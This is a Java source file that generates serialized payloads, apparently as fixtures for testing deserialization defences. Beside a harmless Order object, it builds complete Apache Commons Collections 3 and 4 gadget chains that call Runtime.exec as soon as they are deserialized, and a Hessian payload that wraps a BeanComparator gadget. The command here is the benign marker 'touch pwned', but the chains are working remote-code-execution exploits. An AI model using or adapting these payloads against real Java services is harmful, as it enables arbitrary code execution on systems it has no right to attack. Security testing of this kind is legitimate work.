import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.util.HashMap;
import java.util.Map;

/** Writes what a client sends in a binary format into the directory that it is given. It runs on its own, like an attacker's tool. */
public final class Payloads {
    private static final String[] COMMAND = {"touch", "pwned"};

    public static void main(String[] args) throws Exception {
        Path directory = Paths.get(args[0]);
        Files.write(directory.resolve("order.java"), java(new Order()));
        Files.write(directory.resolve("collections3.java"), java(collections3()));
        Files.write(directory.resolve("collections4.java"), java(collections4()));
        Object gadget = Class.forName("org.apache.commons.beanutils.BeanComparator").getConstructor().newInstance();
        for (boolean ordinary : new boolean[]{true, false}) {
            Object value = ordinary ? new Order() : new Object[]{gadget};
            ByteArrayOutputStream bytes = new ByteArrayOutputStream();
            com.caucho.hessian.io.Hessian2Output out = new com.caucho.hessian.io.Hessian2Output(bytes);
            out.writeObject(value);
            out.flush();
            Files.write(directory.resolve(ordinary ? "order.hessian" : "gadget.hessian"), bytes.toByteArray());
        }
    }

    private static byte[] java(Object value) throws Exception {
        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        try (ObjectOutputStream out = new ObjectOutputStream(bytes)) {
            out.writeObject(value);
        }
        return bytes.toByteArray();
    }

    /** A map that starts a program as soon as it is read, because it asks its key for a hash code. */
    private static Object collections3() throws Exception {
        org.apache.commons.collections.Transformer chain = new org.apache.commons.collections.functors.ChainedTransformer(
            new org.apache.commons.collections.Transformer[]{
                new org.apache.commons.collections.functors.ConstantTransformer(Runtime.class),
                new org.apache.commons.collections.functors.InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),
                new org.apache.commons.collections.functors.InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
                new org.apache.commons.collections.functors.InvokerTransformer("exec", new Class[]{String[].class}, new Object[]{COMMAND}),
                new org.apache.commons.collections.functors.ConstantTransformer("done")});
        Map<Object, Object> lazy = org.apache.commons.collections.map.LazyMap.decorate(new HashMap<>(), new org.apache.commons.collections.functors.ConstantTransformer(1));
        return trigger(new org.apache.commons.collections.keyvalue.TiedMapEntry(lazy, "key"), lazy, chain);
    }

    private static Object collections4() throws Exception {
        org.apache.commons.collections4.Transformer<Object, Object> chain = new org.apache.commons.collections4.functors.ChainedTransformer<>(
            new org.apache.commons.collections4.functors.ConstantTransformer<>(Runtime.class),
            new org.apache.commons.collections4.functors.InvokerTransformer<>("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", new Class[0]}),
            new org.apache.commons.collections4.functors.InvokerTransformer<>("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[0]}),
            new org.apache.commons.collections4.functors.InvokerTransformer<>("exec", new Class[]{String[].class}, new Object[]{COMMAND}),
            new org.apache.commons.collections4.functors.ConstantTransformer<>("done"));
        Map<Object, Object> lazy = org.apache.commons.collections4.map.LazyMap.lazyMap(new HashMap<>(), new org.apache.commons.collections4.functors.ConstantTransformer<>(1));
        return trigger(new org.apache.commons.collections4.keyvalue.TiedMapEntry<>(lazy, "key"), lazy, chain);
    }

    /** Puts the chain in only when the map is ready, so that nothing starts here. */
    private static Object trigger(Object entry, Map<Object, Object> lazy, Object chain) throws Exception {
        Map<Object, Object> map = new HashMap<>();
        map.put(entry, "value");
        lazy.clear();
        Field factory = lazy.getClass().getDeclaredField("factory");
        factory.setAccessible(true);
        factory.set(lazy, chain);
        return map;
    }
}
